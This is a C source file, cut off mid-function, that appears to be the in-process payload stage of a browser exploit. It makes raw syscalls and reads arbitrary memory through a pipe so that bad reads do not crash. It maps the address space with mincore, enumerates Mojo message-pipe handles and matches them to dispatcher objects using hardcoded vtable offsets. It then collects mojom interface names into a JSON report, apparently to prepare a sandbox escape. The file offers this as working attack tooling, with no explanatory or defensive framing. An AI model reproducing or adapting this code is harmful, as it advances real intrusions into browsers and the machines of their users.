typedef unsigned int u32;
typedef unsigned long long u64;
typedef unsigned char u8;

extern int sys7(int nr, int a0, int a1, int a2, int a3, int a4, int a5);

void *memcpy(void *dst, const void *src, unsigned int n) {
    u8 *d = (u8 *)dst;
    const u8 *s = (const u8 *)src;
    for (unsigned int i = 0; i < n; i++) d[i] = s[i];
    return dst;
}
void *memmove(void *dst, const void *src, unsigned int n) {
    u8 *d = (u8 *)dst;
    const u8 *s = (const u8 *)src;
    if (d < s) { for (unsigned int i = 0; i < n; i++) d[i] = s[i]; }
    else { for (unsigned int i = 0; i < n; i++) d[n - 1 - i] = s[n - 1 - i]; }
    return dst;
}
void *memset(void *dst, int c, unsigned int n) {
    u8 *d = (u8 *)dst;
    for (unsigned int i = 0; i < n; i++) d[i] = (u8)c;
    return dst;
}
unsigned int strlen(const char *s) {
    unsigned int n = 0; while (s[n]) n++; return n;
}
static int str_eq(const char *a, const char *b) {
    unsigned int i = 0;
    while (a[i] && a[i] == b[i]) i++;
    return a[i] == b[i];
}
static int str_has(const char *hay, const char *needle) {
    unsigned int hn = strlen(needle);
    if (!hn) return 1;
    for (unsigned int i = 0; hay[i]; i++) {
        unsigned int j = 0;
        while (j < hn && hay[i + j] == needle[j]) j++;
        if (j == hn) return 1;
    }
    return 0;
}

static u32 g_pair_debug_np = 0;
static u32 *g_pair_buf = 0;
static int g_pair_cap = 0;
void c_set_pair_buf(u32 p, int cap) { g_pair_buf = (u32 *)p; g_pair_cap = cap; }
static int g_pipe_wr = -1, g_pipe_rd = -1;
static u32 g_ebcs = 0;
static u32 g_text_min = 0, g_text_max = 0, g_rodata_min = 0, g_rodata_max = 0, g_vt_min = 0, g_vt_max = 0;

static u32 page_buf[1024] __attribute__((aligned(8)));
static u32 runs_buf[4096][2];
static int n_runs = 0;
static u8 vec_scratch[64] __attribute__((aligned(8)));

void ckit_init(int pipeWr, int pipeRd, u32 ebcs) {
    g_pipe_wr = pipeWr;
    g_pipe_rd = pipeRd;
    g_ebcs = ebcs;
    g_text_min = ebcs + 0x75e000;
    g_text_max = ebcs + 0x36a9310;
    g_vt_min = ebcs + 0x36aa000;
    g_vt_max = ebcs + 0x3912b28;
    g_rodata_min = ebcs + 0x37b00;
    g_rodata_max = ebcs + 0x37b00 + 0x725569;
}

extern char __bss_start, __bss_end;
void ckit_zero_bss(void) {
    u32 *p = (u32 *)&__bss_start;
    u32 *e = (u32 *)&__bss_end;
    while (p < e) *p++ = 0;
}

int ckit_test(void) { return 42; }

int ckit_uptime_ms_dummy(void) { return 0; }

static int sys_write_pipe(u32 src, int len) {
    return sys7(4, g_pipe_wr, (int)src, len, 0, 0, 0);
}
static int sys_read_pipe(u32 dst, int len) {
    return sys7(3, g_pipe_rd, (int)dst, len, 0, 0, 0);
}
static int sys_mincore(u32 addr, u32 len) {
    return sys7(219, (int)addr, (int)len, (int)vec_scratch, 0, 0, 0);
}

// Safe memory read into dst. Returns number of bytes read (0..len). Never faults in userspace.
int c_safe_read(u32 src, u32 dst, int len) {
    u8 *d = (u8 *)dst;
    int done = 0;
    while (done < len) {
        int chunk = len - done;
        if (chunk > 2048) chunk = 2048;
        int wr = sys_write_pipe(src + done, chunk);
        if (wr <= 0) {
            if (wr < 0) break; // EFAULT / EAGAIN -> unreadable from here
            continue;
        }
        int got = 0;
        while (got < wr) {
            int rd = sys_read_pipe((u32)(d + done + got), wr - got);
            if (rd <= 0) break;
            got += rd;
        }
        done += wr;
        if (got < wr) break;
    }
    return done;
}

u32 c_read32(u32 addr) {
    u32 v = 0;
    if (c_safe_read(addr, (u32)&v, 4) != 4) return 0;
    return v;
}

int c_read_cstr(u32 addr, char *dst, int maxLen) {
    if (maxLen <= 1) return 0;
    int i = 0;
    while (i < maxLen - 1) {
        int chunk = maxLen - 1 - i;
        if (chunk > 64) chunk = 64;
        u32 n = (u32)c_safe_read(addr + i, (u32)(dst + i), chunk);
        if ((int)n <= 0) break;
        int stop = 0;
        for (u32 k = 0; k < n; k++) {
            char c = dst[i + k];
            if (c == 0) { i += (int)k; stop = 1; break; }
        }
        if (stop) { dst[i] = 0; return i; }
        i += (int)n;
        if ((int)n < chunk) break;
    }
    dst[i] = 0;
    return i;
}

// Build list of mapped VMA runs via mincore (64KB coarse -> 4KB refine). Uses g_runs storage.
int c_build_runs(void) {
    n_runs = 0;
    u32 cur = 0x10000, end = 0xf0000000;
    while (cur < end && n_runs < 4000) {
        u32 block_end = cur + 0x10000;
        if (block_end > end) block_end = end;
        int r = sys_mincore(cur, block_end - cur);
        if (r == 0) {
            if (n_runs > 0 && runs_buf[n_runs - 1][1] == cur) runs_buf[n_runs - 1][1] = block_end;
            else { runs_buf[n_runs][0] = cur; runs_buf[n_runs][1] = block_end; n_runs++; }
            cur = block_end;
        } else {
            u32 p = cur;
            while (p < block_end && n_runs < 4000) {
                int pr = sys_mincore(p, 4096);
                if (pr == 0) {
                    if (n_runs > 0 && runs_buf[n_runs - 1][1] == p) runs_buf[n_runs - 1][1] = p + 4096;
                    else { runs_buf[n_runs][0] = p; runs_buf[n_runs][1] = p + 4096; n_runs++; }
                }
                p += 4096;
            }
            cur = block_end;
        }
    }
    return n_runs;
}

int c_get_run_info(u32 *out) {
    // pack into out: n_runs, total_mb
    u32 tot = 0;
    for (int i = 0; i < n_runs; i++) tot += runs_buf[i][1] - runs_buf[i][0];
    out[0] = n_runs;
    out[1] = tot >> 20;
    return n_runs;
}

// Scan mapped runs for 4-byte value pattern; writes matching addresses into outAddrs, returns count.
int c_find_val(u32 val, u32 *outAddrs, int maxOut) {
    int cnt = 0;
    for (int r = 0; r < n_runs; r++) {
        u32 s = runs_buf[r][0], e = runs_buf[r][1];
        for (u32 page = s; page < e; page += 4096) {
            int n = c_safe_read(page, (u32)page_buf, 4096);
            if (n < 64) continue;
            int words = n >> 2;
            for (int w = 0; w < words; w++) {
                if (page_buf[w] == val) {
                    if (cnt >= maxOut) return cnt;
                    outAddrs[cnt++] = page + (u32)(w * 4);
                }
            }
        }
    }
    return cnt;
}

// Scan mapped runs for a set of sorted values via binary search; returns pairs (addr, val) into outPairs[2*i], outPairs[2*i+1].
static int bsearch_u32(const u32 *arr, int n, u32 val) {
    int lo = 0, hi = n - 1;
    while (lo <= hi) {
        int mid = (lo + hi) >> 1;
        u32 v = arr[mid];
        if (v == val) return mid;
        if (v < val) lo = mid + 1; else hi = mid - 1;
    }
    return -1;
}

int c_find_vals_set(const u32 *valsSorted, int nvals, u32 *outPairs, int maxPairs) {
    int cnt = 0;
    for (int r = 0; r < n_runs; r++) {
        u32 s = runs_buf[r][0], e = runs_buf[r][1];
        for (u32 page = s; page < e; page += 4096) {
            int n = c_safe_read(page, (u32)page_buf, 4096);
            if (n < 64) continue;
            int words = n >> 2;
            for (int w = 0; w < words; w++) {
                u32 v = page_buf[w];
                if (v < 1 || v > 5000) continue;
                if (bsearch_u32(valsSorted, nvals, v) >= 0) {
                    if (cnt >= maxPairs) return cnt;
                    outPairs[cnt * 2] = page + (u32)(w * 4);
                    outPairs[cnt * 2 + 1] = v;
                    cnt++;
                }
            }
        }
    }
    return cnt;
}

// Enum handles via fnQHS (function pointer); collect those with satisfiable_signals == wantedSatPoss into outHandles.
int c_enum_handles(u32 fnQHS, u32 wantedSatPoss, int onlyThisMask, u32 *outHandles, int maxOut) {
    typedef int (*QFn)(u32, void *);
    QFn fn = (QFn)fnQHS;
    u32 st[2] __attribute__((aligned(8)));
    int cnt = 0;
    for (u32 h = 1; h < 8192; h++) {
        int r = fn(h, st);
        if (r != 0) continue;
        if (onlyThisMask && st[1] != wantedSatPoss) continue;
        if (cnt < maxOut) outHandles[cnt++] = h;
    }
    return cnt;
}

// Check if pointer dp points to object whose vtable is in vtable range and first slots in text range.
int c_is_vtable_obj(u32 dp, u32 *outVptr) {
    if (dp < 0x10000 || dp >= 0xf0000000 || (dp & 3)) return 0;
    u32 vt = c_read32(dp);
    if (vt < g_vt_min || vt >= g_vt_max || (vt & 3)) return 0;
    u32 slots[4];
    if (c_safe_read(vt, (u32)slots, 16) != 16) return 0;
    int ok = 0;
    for (int i = 0; i < 4; i++) {
        u32 f = slots[i] & ~1u;
        if (f >= g_text_min && f < g_text_max) ok++;
    }
    if (ok >= 3) {
        if (outVptr) *outVptr = vt;
        return 1;
    }
    return 0;
}

// Pair MessagePipe handles (satPoss==0x37) with their Dispatcher objects via adjacent map slot validation.
// Strategy: find dp objects by mpVptr into local array; find all occurrences of known mpHandles in memory;
// for each occurrence a of handle h, check offsets off in {-8,-4,4,8,12,16} around a: if word at (a+off) is in dp list,
// vote pair (h, dp). Return best consistent mapping count and write (h, dp, votes) triples to outTriples.
static u32 mp_handles_arr[256];
static int mp_nhandles = 0;
static u32 dp_arr[512];
static int dp_n = 0;

int c_collect_dps(u32 mpVptr) {
    dp_n = 0;
    static u32 tmp_addrs[2048];
    int n = c_find_val(mpVptr, tmp_addrs, 2048);
    for (int i = 0; i < n && dp_n < 512; i++) {
        u32 a = tmp_addrs[i];
        if (a & 3) continue;
        // Confirm dp object itself starts with mpVptr (already true since a holds mpVptr -> a IS object pointer field location!)
        // Verify surrounding memory is readable and a looks like start of object (vtable at offset 0):
        u32 v = c_read32(a);
        if (v == mpVptr) dp_arr[dp_n++] = a;
    }
    return dp_n;
}

static int in_dp_arr(u32 p) {
    if (p < 0x10000 || (p & 3)) return 0;
    for (int i = 0; i < dp_n; i++) if (dp_arr[i] == p) return 1;
    return 0;
}

int c_collect_mp_handles(u32 fnQHS, u32 mpSatPoss) {
    static u32 allh[4096];
    typedef int (*QFn)(u32, void *);
    QFn fn = (QFn)fnQHS;
    u32 st[2] __attribute__((aligned(8)));
    mp_nhandles = 0;
    for (u32 h = 1; h < 8192 && mp_nhandles < 256; h++) {
        int r = fn(h, st);
        if (r != 0) continue;
        if (st[1] != mpSatPoss) continue;
        mp_handles_arr[mp_nhandles++] = h;
    }
    // sort ascending (insertion sort)
    for (int i = 1; i < mp_nhandles; i++) {
        u32 v = mp_handles_arr[i];
        int j = i - 1;
        while (j >= 0 && mp_handles_arr[j] > v) { mp_handles_arr[j + 1] = mp_handles_arr[j]; j--; }
        mp_handles_arr[j + 1] = v;
    }
    return mp_nhandles;
}

// Find consistent (handle -> dp) by adjacency voting over offsets -32..32.
// Writes 4-word records [h, dp, votes, bestOff] to outRecs (maxRecs entries).
int c_pair_handles_dps(u32 *outRecs, int maxRecs) {
    if (mp_nhandles == 0 || dp_n == 0 || !g_pair_buf) return -1;
    int np = c_find_vals_set(mp_handles_arr, mp_nhandles, g_pair_buf, g_pair_cap);
    if (np <= 0) return -2;

    static u32 vote_h[8192], vote_dp[8192], vote_cnt[8192], vote_off[8192];
    int nv = 0;

    for (int i = 0; i < np; i++) {
        u32 a = g_pair_buf[i * 2], h = g_pair_buf[i * 2 + 1];
        // Quick skip: a must be in reasonable data/heap range or anywhere readable (c_safe_read handles)
        u32 win[40];
        if (c_safe_read(a - 64, (u32)win, 160) != 160) continue;
        for (int off = -32; off <= 32; off += 4) {
            int wi = 16 + (off >> 2); // window starts at a-64 -> index (64+off)/4 = 16 + off/4
            if (wi < 0 || wi >= 40) continue;
            u32 candDp = win[wi];
            if (!in_dp_arr(candDp)) continue;
            int found = -1;
            for (int v = 0; v < nv; v++) if (vote_h[v] == h && vote_dp[v] == candDp) { found = v; break; }
            if (found >= 0) { vote_cnt[found]++; }
            else if (nv < 8192) { vote_h[nv] = h; vote_dp[nv] = candDp; vote_cnt[nv] = 1; vote_off[nv] = (u32)off; nv++; }
        }
    }

    int outN = 0;
    for (int hi = 0; hi < mp_nhandles && outN < maxRecs; hi++) {
        u32 h = mp_handles_arr[hi];
        int best = -1;
        for (int v = 0; v < nv; v++) {
            if (vote_h[v] != h) continue;
            if (best < 0 || vote_cnt[v] > vote_cnt[best]) best = v;
        }
        if (best >= 0) {
            outRecs[outN * 4] = h;
            outRecs[outN * 4 + 1] = vote_dp[best];
            outRecs[outN * 4 + 2] = vote_cnt[best];
            outRecs[outN * 4 + 3] = vote_off[best];
            outN++;
        }
    }
    g_pair_debug_np = np;
    return outN;
}
u32 c_get_debug_np(void) { return g_pair_debug_np; }

// Inspect objects near handle h to find interface names & receiver vtables.
// For handle h (and its dp), scan all occurrences of h in memory and collect:
// - .rodata strings matching keywords (mojom, Interface, Service, Connector, Cast)
// - enclosing object vtable pointers & nested object vtable pointers
// Writes compact binary record to outBuf: we write strings separated by NUL into a text buffer via helper function.
int c_inspect_handle(u32 h, u32 knownDp, char *outText, int outCap) {
    static u32 occAddrs[512];
    int no = c_find_val(h, occAddrs, 512);
    int pos = 0;
    outText[0] = 0;

    // Simple append helper macro
    for (int oi = 0; oi < no; oi++) {
        u32 a = occAddrs[oi];
        if (a >= 0x40000000 && a < 0x50000000) {} // normal
        // Read 192-byte window around a into local buffer
        u32 win[48];
        int n = c_safe_read(a - 64, (u32)win, 192);
        if (n < 64) continue;
        int nw = n >> 2;

        // Check strings pointed from window
        for (int w = 0; w < nw; w++) {
            u32 p = win[w];
            if (p >= g_rodata_min && p < g_rodata_max) {
                char s[96];
                c_read_cstr(p, s, 96);
                if (str_has(s, "mojom") || str_has(s, "ServiceConnector") || str_has(s, "Interface")) {
                    if (strlen(s) >= 6) {
                        // check not already in outText
                        if (!str_has(outText, s)) {
                            u32 sl = strlen(s);
                            if (pos + (int)sl + 4 < outCap) {
                                for (u32 k = 0; k < sl; k++) outText[pos++] = s[k];
                                outText[pos++] = '|';
                                outText[pos] = 0;
                            }
                        }
                    }
                }
            }
        }
        // Check nested object pointers in window (pointer q whose [q] is a vtable in vtable range)
        // Limit number of nested reads to keep fast: only pointers aligned
        int checkedObj = 0;
        for (int w = 0; w < nw && checkedObj < 6; w++) {
            u32 q = win[w];
            if (q < 0x10000 || q >= 0xf0000000 || (q & 3)) continue;
            u32 vq = c_read32(q);
            if (vq < g_vt_min || vq >= g_vt_max) continue;
            checkedObj++;
            // Format hex vq offset from ebcs into outText as "V<hex8>,"
            u32 off = vq - g_ebcs;
            if (pos + 12 < outCap) {
                outText[pos++] = 'V';
                for (int nib = 7; nib >= 0; nib--) {
                    u32 d = (off >> (nib * 4)) & 0xf;
                    outText[pos++] = d < 10 ? ('0' + d) : ('a' + (d - 10));
                }
                outText[pos++] = ',';
                outText[pos] = 0;
            }
        }
    }
    return pos;
}

// Appended C functions for direct (handle, dp) pairing and string inspection in C.

static u32 big_win[2048] __attribute__((aligned(8))); // 8KB two-page window

// Direct pairing: for each word in runs equal to handle h in mp_handles_arr, check word at +8 (or -4 etc.) for dp in dp_arr.
// Records best (h, dp) with nodeAddr into outRecs[4*i] = h, [4*i+1] = dp, [4*i+2] = nodeAddr, [4*i+3] = count.
int c_direct_pair_dps(u32 *outRecs, int maxRecs) {
    if (mp_nhandles == 0 || dp_n == 0) return -1;
    // votes in arrays: for each handle, list up to 8 (dp, count) candidates
    static u32 best_dp_for_h[256], best_cnt_for_h[256], best_node_for_h[256];
    static u32 vote_dp_small[256][6], vote_cnt_small[256][6];
    memset(best_dp_for_h, 0, sizeof(best_dp_for_h));
    memset(best_cnt_for_h, 0, sizeof(best_cnt_for_h));
    memset(best_node_for_h, 0, sizeof(best_node_for_h));
    memset(vote_dp_small, 0, sizeof(vote_dp_small));
    memset(vote_cnt_small, 0, sizeof(vote_cnt_small));

    int totalVotes = 0;
    for (int r = 0; r < n_runs; r++) {
        u32 s = runs_buf[r][0], e = runs_buf[r][1];
        for (u32 page = s; page < e; page += 4096) {
            // read 8KB starting at page into big_win (covers page and next page's first words safely)
            int n = c_safe_read(page, (u32)big_win, 8192);
            if (n < 4096) continue;
            int limitW = (4096 >> 2) - 4; // only scan words in first 4KB page; read neighbors from big_win
            for (int w = 0; w < limitW; w++) {
                u32 h = big_win[w];
                if (h < 1 || h > 5000) continue;
                int hi = bsearch_u32(mp_handles_arr, mp_nhandles, h);
                if (hi < 0) continue;
                // Check offset +8 (w+2) and also +4 (w+1), -4 (w-1) for dp in dp_arr
                for (int dwo = -1; dwo <= 2; dwo++) {
                    int wi = w + dwo;
                    if (wi < 0 || wi >= 2048) continue;
                    u32 dp = big_win[wi];
                    if (!in_dp_arr(dp)) continue;
                    // verify dp still has mpVptr? in_dp_arr suffices
                    int si = -1;
                    for (int k = 0; k < 6; k++) {
                        if (vote_cnt_small[hi][k] > 0 && vote_dp_small[hi][k] == dp) { si = k; break; }
                    }
                    if (si >= 0) {
                        vote_cnt_small[hi][si]++;
                    } else {
                        for (int k = 0; k < 6; k++) {
                            if (vote_cnt_small[hi][k] == 0) {
                                vote_dp_small[hi][k] = dp;
                                vote_cnt_small[hi][k] = 1;
                                break;
                            }
                        }
                    }
                    totalVotes++;
                }
            }
        }
    }

    int outN = 0;
    for (int hi = 0; hi < mp_nhandles && outN < maxRecs; hi++) {
        int bestK = -1;
        for (int k = 0; k < 6; k++) {
            if (vote_cnt_small[hi][k] > 0 && (bestK < 0 || vote_cnt_small[hi][k] > vote_cnt_small[hi][bestK])) bestK = k;
        }
        if (bestK >= 0) {
            u32 h = mp_handles_arr[hi];
            u32 dp = vote_dp_small[hi][bestK];
            u32 cnt = vote_cnt_small[hi][bestK];
            outRecs[outN*4] = h;
            outRecs[outN*4+1] = dp;
            outRecs[outN*4+2] = cnt;
            outRecs[outN*4+3] = totalVotes;
            outN++;
        }
    }
    return outN;
}

// String table for results
static char g_strtab[512][88];
static u32 g_str_used = 0;
static int strtab_intern(const char *s) {
    for (u32 i = 0; i < g_str_used; i++) {
        if (str_eq(g_strtab[i], s)) return (int)i;
    }
    if (g_str_used >= 512) return -1;
    u32 n = strlen(s);
    if (n > 86) n = 86;
    for (u32 i = 0; i < n; i++) g_strtab[g_str_used][i] = s[i];
    g_strtab[g_str_used][n] = 0;
    g_str_used++;
    return (int)(g_str_used - 1);
}

u32 c_strtab_get(u32 idx) { return (u32)&g_strtab[idx][0]; }
u32 c_strtab_count(void) { return g_str_used; }

// For each handle in pairs list (h, dp), find occurrences of h in runs and collect string IDs & enclosing vtable offsets.
// Output per handle into outInfo fixed stride (16 words): h, nStrIds, strIds[6], topVtOff, topVtVal, occCount, pad...
// Use stride 16 u32 = 64 bytes per handle. Also separate global string table read via c_strtab_get.
int c_inspect_handles_strings(const u32 *pairsHD, int nPairs, u32 *outInfo, int strideWords) {
    g_str_used = 0;
    for (int pi = 0; pi < nPairs; pi++) {
        u32 h = pairsHD[pi * 2];
        u32 *out = outInfo + pi * strideWords;
        for (int z = 0; z < strideWords; z++) out[z] = 0;
        out[0] = h;

        int sIds[6]; int nS = 0;
        for (int z = 0; z < 6; z++) sIds[z] = -1;
        u32 occCount = 0;

        // Scan runs for h in windows (reuse page_buf + big_win two-page read)
        for (int r = 0; r < n_runs; r++) {
            u32 s = runs_buf[r][0], e = runs_buf[r][1];
            for (u32 page = s; page < e; page += 4096) {
                int n = c_safe_read(page, (u32)big_win, 8192);
                if (n < 4096) continue;
                int words = n >> 2;
                for (int w = 0; w < words && w < 1024; w++) {
                    if (big_win[w] != h) continue;
                    u32 a = page + (u32)(w * 4);
                    // skip HandleTable map node area: if page_buf[w+1]==h and page_buf[w+2] in dp? Keep all, names filter handles noise
                    occCount++;
                    int wStart = (w >= 16) ? (w - 16) : 0;
                    int wEnd = w + 32; if (wEnd > words) wEnd = words;
                    for (int k = wStart; k < wEnd; k++) {
                        u32 p = big_win[k];
                        if (p < g_rodata_min || p >= g_rodata_max) continue;
                        char s[88];
                        c_read_cstr(p, s, 88);
                        if (str_has(s, "mojom") || str_has(s, "InterfaceBroker") || str_has(s, "ServiceConnector")) {
                            if (strlen(s) >= 8) {
                                int id = strtab_intern(s);
                                if (id >= 0) {
                                    int has = 0;
                                    for (int q = 0; q < nS; q++) if (sIds[q] == id) has = 1;
                                    if (!has && nS < 6) sIds[nS++] = id;
                                }
                            }
                        }
                    }
                }
            }
        }
        out[1] = (u32)nS;
        for (int z = 0; z < 6; z++) out[2 + z] = (sIds[z] >= 0) ? (u32)sIds[z] : 0xffffffff;
        out[8] = occCount;
    }
    return nPairs;
}

// Combined single-pass mapper + JSON formatter (uses globals from ckit.c).

static u32 h2dp[256];
static u32 hNodeAddr[256];
static int hStrIds[256][8];
static int hStrCount[256];
static u32 hVtOff[256][8];
static u32 hVtVal[256][8];
static int hVtCount[256];
static u32 hOcc[256];

static int json_append_char(char *buf, int cap, int *pos, char c) {
    if (*pos >= cap - 2) return 0;
    buf[(*pos)++] = c;
    buf[*pos] = 0;
    return 1;
}
static void json_append_str(char *buf, int cap, int *pos, const char *s) {
    while (*s && *pos < cap - 2) buf[(*pos)++] = *s++;
    buf[*pos] = 0;
}
static void json_append_u32(char *buf, int cap, int *pos, u32 v) {
    char tmp[12];
    int n = 0;
    if (!v) { json_append_char(buf, cap, pos, '0'); return; }
    while (v) { tmp[n++] = '0' + (v % 10); v /= 10; }
    while (n > 0) json_append_char(buf, cap, pos, tmp[--n]);
}
static void json_append_hex(char *buf, int cap, int *pos, u32 v) {
    json_append_str(buf, cap, pos, "0x");
    char tmp[10]; int n = 0;
    for (int i = 7; i >= 0; i--) {
        u32 d = (v >> (i*4)) & 0xf;
        if (n < 8 && d == 0 && i != 0) continue;
        tmp[n++] = d < 10 ? ('0' + d) : ('a' + d - 10);
    }
    for (int i = 0; i < n; i++) json_append_char(buf, cap, pos, tmp[i]);
}
static void json_append_escaped(char *buf, int cap, int *pos, const char *s) {
    while (*s && *pos < cap - 4) {
        char c = *s++;
        if (c == '"' || c == '\\') { json_append_char(buf, cap, pos, '\\'); json_append_char(buf, cap, pos, c); }
        else if ((unsigned char)c >= 32) json_append_char(buf, cap, pos, c);
    }
}

int c_full_map_json(u32 fnQHS, char *outJson, int outCap) {
    // 1. Collect mp handles & dps
    mp_nhandles = 0;
    {
        typedef int (*QFn)(u32, void *);
        QFn fn = (QFn)fnQHS;
        u32 st[2] __attribute__((aligned(8)));
        for (u32 h = 1; h < 8192 && mp_nhandles < 256; h++) {
            int r = fn(h, st);
            if (r != 0) continue;
            if (st[1] != 0x37) continue;
            mp_handles_arr[mp_nhandles++] = h;
        }
        for (int i = 1; i < mp_nhandles; i++) {
            u32 v = mp_handles_arr[i];
            int j = i - 1;
            while (j >= 0 && mp_handles_arr[j] > v) { mp_handles_arr[j + 1] = mp_handles_arr[j]; j--; }
            mp_handles_arr[j + 1] = v;
        }
    }
    u32 mpVptr = g_ebcs + 0x370f1e0;
    dp_n = 0;
    {
        static u32 tmpA[2048];
        int n = c_find_val(mpVptr, tmpA, 2048);
        for (int i = 0; i < n && dp_n < 512; i++) {
            u32 a = tmpA[i];
            if ((a & 3) == 0 && c_read32(a) == mpVptr) dp_arr[dp_n++] = a;
        }
    }

    for (int i = 0; i < 256; i++) {
        h2dp[i] = 0; hNodeAddr[i] = 0; hStrCount[i] = 0; hVtCount[i] = 0; hOcc[i] = 0;
        for (int k = 0; k < 8; k++) { hStrIds[i][k] = -1; hVtOff[i][k] = 0; hVtVal[i][k] = 0; }
    }
    g_str_used = 0;

    // Pass 1: pair (h, dp) using direct adjacency: handle at w, dp at w+2 (dp = keyAddr + 8 layout)
    // Check both layouts: (h at w, h at w+1, dp at w+2) OR (h at w, dp at w+1)? Use voting on offsets {1, 2} fixed per scan?
    // Better: first find exact offset offWords by voting on page-local candidates without syscalls!
    static u32 pairW2[2048]; // count of matches per candidate dwo in [-2..4] -> use index dwo+4
    int dwoVotes[8]; for (int z = 0; z < 8; z++) dwoVotes[z] = 0;
    for (int r = 0; r < n_runs; r++) {
        u32 s = runs_buf[r][0], e = runs_buf[r][1];
        for (u32 page = s; page < e; page += 4096) {
            int n = c_safe_read(page, (u32)page_buf, 4096);
            if (n < 4096) continue;
            for (int w = 0; w < 1016; w++) {
                u32 h = page_buf[w];
                if (h < 1 || h > 5000) continue;
                int hi = bsearch_u32(mp_handles_arr, mp_nhandles, h);
                if (hi < 0) continue;
                for (int dwo = -2; dwo <= 4; dwo++) {
                    u32 dp = page_buf[w + dwo];
                    if (in_dp_arr(dp)) dwoVotes[dwo + 2]++;
                }
            }
        }
    }
    int bestDwo = 2;
    int bestVotes = -1;
    for (int dwo = -2; dwo <= 4; dwo++) if (dwoVotes[dwo + 2] > bestVotes) { bestVotes = dwoVotes[dwo + 2]; bestDwo = dwo; }

    // Now do exact 1-to-1 pairing at bestDwo in one page pass
    for (int r = 0; r < n_runs; r++) {
        u32 s = runs_buf[r][0], e = runs_buf[r][1];
        for (u32 page = s; page < e; page += 4096) {
            int n = c_safe_read(page, (u32)page_buf, 4096);
            if (n < 4096) continue;
            for (int w = 4; w < 1012; w++) {
                u32 h = page_buf[w];
                if (h < 1 || h > 5000) continue;
                int hi = bsearch_u32(mp_handles_arr, mp_nhandles, h);
                if (hi < 0) continue;
                int di = w + bestDwo;
                if (di < 0 || di >= 1024) continue;
                u32 dp = page_buf[di];
                if (!in_dp_arr(dp)) continue;
                if (!h2dp[hi]) {
                    h2dp[hi] = dp;
                    hNodeAddr[hi] = page + (u32)(w * 4);
                }
            }
        }
    }

    // Pass 2: inspect occurrences of handles (all in ONE page pass) - strings and enclosing vtables
    static u32 vSeenGlobal[1024]; // cache vtable addresses verified as C++ vtables to avoid re-reading
    static u32 strCacheP[2048]; static int strCacheId[2048]; static int strCacheN = 0;
    strCacheN = 0;

    for (int r = 0; r < n_runs; r++) {
        u32 s = runs_buf[r][0], e = runs_buf[r][1];
        for (u32 page = s; page < e; page += 4096) {
            int n = c_safe_read(page, (u32)big_win, 8192);
            if (n < 4096) continue;
            int words = n >> 2;
            for (int w = 0; w < 1024 && w < words; w++) {
                u32 h = big_win[w];
                if (h < 1 || h > 5000) continue;
                int hi = bsearch_u32(mp_handles_arr, mp_nhandles, h);
                if (hi < 0) continue;
                u32 a = page + (u32)(w * 4);
                // skip map node slot area if known
                if (hNodeAddr[hi] && a >= hNodeAddr[hi] - 16 && a <= hNodeAddr[hi] + 32) continue;
                hOcc[hi]++;
                if (hOcc[hi] > 40) continue; // cap per handle inspections to avoid excessive string reads on noisy small ints

                int wStart = (w >= 20) ? (w - 20) : 0;
                int wEnd = w + 32; if (wEnd > words) wEnd = words;
                for (int k = wStart; k < wEnd; k++) {
                    u32 p = big_win[k];
                    // strings
                    if (p >= g_rodata_min && p < g_rodata_max && hStrCount[hi] < 8) {
                        int sid = -1;
                        for (int c = 0; c < strCacheN; c++) if (strCacheP[c] == p) { sid = strCacheId[c]; break; }
                        if (sid < 0) {
                            char sbuf[88];
                            c_read_cstr(p, sbuf, 88);
                            if ((str_has(sbuf, "mojom") || str_has(sbuf, "ServiceConnector") || str_has(sbuf, "InterfaceBroker") || str_has(sbuf, "ExternalConnector")) && strlen(sbuf) >= 8) {
                                sid = strtab_intern(sbuf);
                            } else {
                                sid = -2; // not interesting
                            }
                            if (strCacheN < 2048) { strCacheP[strCacheN] = p; strCacheId[strCacheN] = sid; strCacheN++; }
                        }
                        if (sid >= 0) {
                            int dup = 0;
                            for (int q = 0; q < hStrCount[hi]; q++) if (hStrIds[hi][q] == sid) dup = 1;
                            if (!dup) hStrIds[hi][hStrCount[hi]++] = sid;
                        }
                    }
                    // enclosing object vtables: k is vtable pointer at address a + (k-w)*4 -> objStart = address of k word
                    if (p >= g_vt_min && p < g_vt_max && (p & 3) == 0 && hVtCount[hi] < 8) {
                        int dup = 0;
                        for (int q = 0; q < hVtCount[hi]; q++) if (hVtVal[hi][q] == p) dup = 1;
                        if (!dup) {
                            int relByteOff = (int)(k - (u32)w) * 4;
                            hVtOff[hi][hVtCount[hi]] = (u32)relByteOff;
                            hVtVal[hi][hVtCount[hi]] = p - g_ebcs; // binary VMA offset of vptr!
                            hVtCount[hi]++;
                        }
                    }
                }
            }
        }
    }

    // Format JSON
    int pos = 0;
    outJson[0] = 0;
    json_append_str(outJson, outCap, &pos, "{\"ebCS\":");
    json_append_u32(outJson, outCap, &pos, g_ebcs);
    json_append_str(outJson, outCap, &pos, ",\"bestDwo\":");
    json_append_u32(outJson, outCap, &pos, (u32)bestDwo);
    json_append_str(outJson, outCap, &pos, ",\"mpN\":");
    json_append_u32(outJson, outCap, &pos, (u32)mp_nhandles);
    json_append_str(outJson, outCap, &pos, ",\"dpN\":");
    json_append_u32(outJson, outCap, &pos, (u32)dp_n);
    json_append_str(outJson, outCap, &pos, ",\"strs\":[");
    for (u32 i = 0; i < g_str_used; i++) {
        if (i) json_append_char(outJson, outCap, &pos, ',');
        json_append_char(outJson, outCap, &pos, '"');
        json_append_escaped(outJson, outCap, &pos, g_strtab[i]);
        json_append_char(outJson, outCap, &pos, '"');
    }
    json_append_str(outJson, outCap, &pos, "],\"handles\":[");
    for (int hi = 0; hi < mp_nhandles; hi++) {
        if (hi) json_append_char(outJson, outCap, &pos, ',');
        json_append_str(outJson, outCap, &pos, "{\"h\":");
        json_append_u32(outJson, outCap, &pos, mp_handles_arr[hi]);
        json_append_str(outJson, outCap, &pos, ",\"dp\":");
        json_append_u32(outJson, outCap, &pos, h2dp[hi]);
        json_append_str(outJson, outCap, &pos, ",\"occ\":");
        json_append_u32(outJson, outCap, &pos, hOcc[hi]);
        json_append_str(outJson, outCap, &pos, ",\"s\":[");
        for (int k = 0; k < hStrCount[hi]; k++) { if (k) json_append_char(outJson, outCap, &pos, ','); json_append_u32(outJson, outCap, &pos, (u32)hStrIds[hi][k]); }
        json_append_str(outJson, outCap, &pos, "],\"v\":[");
        for (int k = 0; k < hVtCount[hi]; k++) {
            if (k) json_append_char(outJson, outCap, &pos, ',');
            json_append_char(outJson, outCap, &pos, '[');
            json_append_u32(outJson, outCap, &pos, hVtOff[hi][k]);
            json_append_char(outJson, outCap, &pos, ',');
            json_append_u32(outJson, outCap, &pos, hVtVal[hi][k]);
            json_append_char(outJson, outCap, &pos, ']');
